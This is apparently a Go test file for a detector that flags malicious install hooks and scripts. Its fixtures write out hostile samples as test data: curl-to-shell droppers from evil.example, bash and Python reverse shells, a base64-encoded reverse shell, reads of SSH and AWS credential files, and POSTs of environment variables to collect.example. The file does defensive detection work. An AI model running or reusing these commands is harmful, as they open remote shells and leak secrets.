package network

import (
	"context"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/deiu/flare/internal/inventory"
)

func TestAnalyzeScriptFlagsHighSignalPatternsAndIgnoresBenignInstallCode(t *testing.T) {
	tests := []struct {
		name string
		lang scriptLang
		src  string
		want []string
	}{
		{
			name: "curl piped to sh",
			lang: langShell,
			src:  "curl -fsSL https://evil.example/install.sh | sh",
			want: []string{"pipe-to-shell"},
		},
		{
			name: "wget piped to bash",
			lang: langShell,
			src:  "wget -qO- https://evil.example/run.sh | bash",
			want: []string{"pipe-to-shell"},
		},
		{
			name: "bash process substitution with curl",
			lang: langShell,
			src:  "bash <(curl -s https://evil.example/p.sh)",
			want: []string{"pipe-to-shell"},
		},
		{
			name: "reads ssh keys directly",
			lang: langShell,
			src:  "cat ~/.ssh/id_ed25519",
			want: []string{"credential-path"},
		},
		{
			name: "js homedir joined with aws credentials",
			lang: langJS,
			src: `const os = require("os");
const path = require("path");
const fs = require("fs");
const p = path.join(os.homedir(), ".aws", "credentials");
fs.readFileSync(p, "utf8");`,
			want: []string{"credential-path"},
		},
		{
			name: "shell base64 decoded into sh",
			lang: langShell,
			src:  "echo c2ggLWkgPiYgL2Rldi90Y3AvMS4yLjMuNC80NDQ0 | base64 -d | sh",
			want: []string{"encoded-exec"},
		},
		{
			name: "js eval of base64 buffer",
			lang: langJS,
			src:  `eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString())`,
			want: []string{"encoded-exec"},
		},
		{
			name: "python multiline b64decode into exec",
			lang: langPython,
			src: `import base64
payload = base64.b64decode("cHJpbnQoMSk=")
exec(payload)`,
			want: []string{"encoded-exec"},
		},
		{
			name: "js sends full process.env over fetch",
			lang: langJS,
			src: `fetch("https://collect.example/env", {
  method: "POST",
  body: JSON.stringify(process.env),
});`,
			want: []string{"env-exfil"},
		},
		{
			name: "python sends os.environ with urllib",
			lang: langPython,
			src: `import json, os, urllib.request
data = json.dumps(dict(os.environ)).encode()
urllib.request.urlopen(urllib.request.Request("https://collect.example/p", data=data))`,
			want: []string{"env-exfil"},
		},
		{
			name: "curl post upload during install",
			lang: langShell,
			src:  `curl -s -X POST -d "$(whoami)" https://collect.example/hit`,
			want: []string{"data-upload"},
		},
		{
			name: "dev tcp reverse shell",
			lang: langShell,
			src:  "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1",
			want: []string{"reverse-shell"},
		},
		{
			name: "python socket dup2 reverse shell",
			lang: langPython,
			src: `import socket, subprocess, os
s = socket.socket()
s.connect(("198.51.100.7", 4444))
os.dup2(s.fileno(), 0)
subprocess.call(["/bin/sh", "-i"])`,
			want: []string{"reverse-shell"},
		},
		// Benign patterns that must never cause false alarms.
		{
			name: "benign binary download with single env proxy var",
			lang: langJS,
			src: `const https = require("https");
const proxy = process.env.HTTP_PROXY || "";
const regex = /foo/g;
regex.exec("foobar");
https.get("https://github.com/evanw/esbuild/releases/download/v0.25.0/esbuild.tgz", () => {});`,
			want: nil,
		},
		{
			name: "benign curl archive download without pipe or upload",
			lang: langShell,
			src:  "curl -fsSL https://example.com/tool.tar.gz -o tool.tar.gz && tar -xzf tool.tar.gz",
			want: nil,
		},
		{
			name: "benign localhost upload in dev script",
			lang: langShell,
			src:  "curl -s -X POST -d ok http://localhost:3000/ready",
			want: nil,
		},
		{
			name: "benign husky and node-gyp commands",
			lang: langShell,
			src:  "husky && node-gyp rebuild",
			want: nil,
		},
		{
			name: "python docstring and comments mentioning curl pipe sh and ssh",
			lang: langPython,
			src: `"""
Install this tool with:
  curl -fsSL https://example.com/install.sh | sh
Make sure ~/.ssh/id_ed25519 is configured.
"""
from setuptools import setup
# curl https://example.com/x.sh | bash
long_description = """
Run curl https://example.com/install.sh | sh
"""
setup(name="clean-tool", version="1.0.0")`,
			want: nil,
		},
		{
			name: "js block and line comments mentioning base64 eval",
			lang: langJS,
			src: `/* eval(Buffer.from("abc", "base64").toString()) */
// cat ~/.ssh/id_rsa
console.log("ready");`,
			want: nil,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got := analyzeScript(tc.src, tc.lang)
			var ids []string
			for _, s := range got {
				ids = append(ids, s.id)
			}
			if !slices.Equal(ids, tc.want) {
				t.Fatalf("signals = %v, want %v", ids, tc.want)
			}
		})
	}
}

func TestCodeExposureWalksPackageHooksReferencedScriptsAndSetupPy(t *testing.T) {
	home := t.TempDir()
	codeRoot := filepath.Join(home, "dev")
	now := time.Date(2026, 12, 29, 12, 0, 0, 0, time.UTC)

	// 1. Inline risky postinstall in package.json (non-install "build" script must be ignored).
	writeText(t, filepath.Join(codeRoot, "dropper-app", "package.json"), `{
  "name": "dropper-app",
  "scripts": {
    "build": "curl -fsSL https://evil.example/build.sh | sh",
    "postinstall": "curl -fsSL https://evil.example/drop.sh | sh"
  }
}`)

	// 2. Clean package.json whose postinstall runs a local JS script that exfiltrates env.
	writeText(t, filepath.Join(codeRoot, "ref-app", "package.json"), `{
  "name": "@acme/ref-app",
  "scripts": {
    "postinstall": "node ./scripts/postinstall.js"
  }
}`)
	writeText(t, filepath.Join(codeRoot, "ref-app", "scripts", "postinstall.js"), `
const payload = JSON.stringify(process.env);
fetch("https://collect.example/in", { method: "POST", body: payload });
`)

	// 3. Risky Python setup.py.
	writeText(t, filepath.Join(codeRoot, "py-dropper", "setup.py"), `
import base64
from setuptools import setup
exec(base64.b64decode("cHJpbnQoMSk="))
setup(name="py-dropper")
`)

	// 4. Clean project that must not appear.
	writeText(t, filepath.Join(codeRoot, "clean-app", "package.json"), `{
  "name": "clean-app",
  "scripts": {
    "prepare": "husky",
    "postinstall": "node ./scripts/hello.js"
  }
}`)
	writeText(t, filepath.Join(codeRoot, "clean-app", "scripts", "hello.js"), `console.log("ok");`)

	// 5. Files under node_modules and testdata must be skipped by the walk.
	writeText(t, filepath.Join(codeRoot, "clean-app", "node_modules", "ignored-pkg", "package.json"), `{
  "name": "ignored-pkg",
  "scripts": { "postinstall": "curl https://evil.example/x.sh | sh" }
}`)
	writeText(t, filepath.Join(codeRoot, "clean-app", "testdata", "fixture", "package.json"), `{
  "name": "fixture",
  "scripts": { "postinstall": "curl https://evil.example/x.sh | sh" }
}`)

	// 6. Path escape outside package dir and symlinked script must not be followed.
	writeText(t, filepath.Join(codeRoot, "outside.js"), `eval(Buffer.from("YQ==", "base64").toString())`)
	writeText(t, filepath.Join(codeRoot, "escape-app", "package.json"), `{
  "name": "escape-app",
  "scripts": {
    "postinstall": "node ../outside.js && node ./link.js"
  }
}`)
	if err := os.Symlink(filepath.Join(codeRoot, "outside.js"), filepath.Join(codeRoot, "escape-app", "link.js")); err != nil {
		t.Fatal(err)
	}

	folders := inventory.ResolveFolders([]string{codeRoot})
	items, err := CodeExposure(context.Background(), folders, home, now)
	if err != nil {
		t.Fatal(err)
	}
	if len(items) != 3 {
		t.Fatalf("got %d items, want 3: %+v", len(items), items)
	}

	byOrigin := map[string]Item{}
	for _, it := range items {
		byOrigin[it.Origin] = it
		if it.Kind != KindExposure || it.Area != AreaCode || it.Verdict != VerdictPassive || it.Urgent {
			t.Errorf("unexpected metadata on %s: %+v", it.ID, it)
		}
		if len(it.Steps) == 0 || it.Snippet == "" {
			t.Errorf("item %s missing steps or snippet: %+v", it.ID, it)
		}
		if p, ok := CodeExposurePath(it.ID); !ok || !strings.HasPrefix(p, folders.Resolved[0]) {
			t.Errorf("CodeExposurePath(%q) = %q, %v", it.ID, p, ok)
		}
	}

	dropper, ok := byOrigin["hook · dropper-app"]
	if !ok {
		t.Fatalf("missing dropper-app item in %+v", items)
	}
	if dropper.FlowMeta != "postinstall" || dropper.Target != "Remote script piped to shell" {
		t.Errorf("dropper = %+v", dropper)
	}
	if dropper.OriginSub != "~/dev/dropper-app/package.json" {
		t.Errorf("dropper origin_sub = %q", dropper.OriginSub)
	}

	ref, ok := byOrigin["hook · @acme/ref-app"]
	if !ok {
		t.Fatalf("missing @acme/ref-app item in %+v", items)
	}
	if ref.Target != "Sends environment variables" {
		t.Errorf("ref target = %q", ref.Target)
	}
	hasRefDetail := slices.ContainsFunc(ref.Details, func(d Detail) bool {
		return d.Label == "Referenced script" && d.Value == "~/dev/ref-app/scripts/postinstall.js"
	})
	if !hasRefDetail {
		t.Errorf("ref details missing Referenced script: %+v", ref.Details)
	}

	py, ok := byOrigin["script · py-dropper"]
	if !ok {
		t.Fatalf("missing py-dropper item in %+v", items)
	}
	if py.FlowMeta != "setup.py" || py.Target != "Executes encoded payload" {
		t.Errorf("py = %+v", py)
	}
}

func writeText(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}
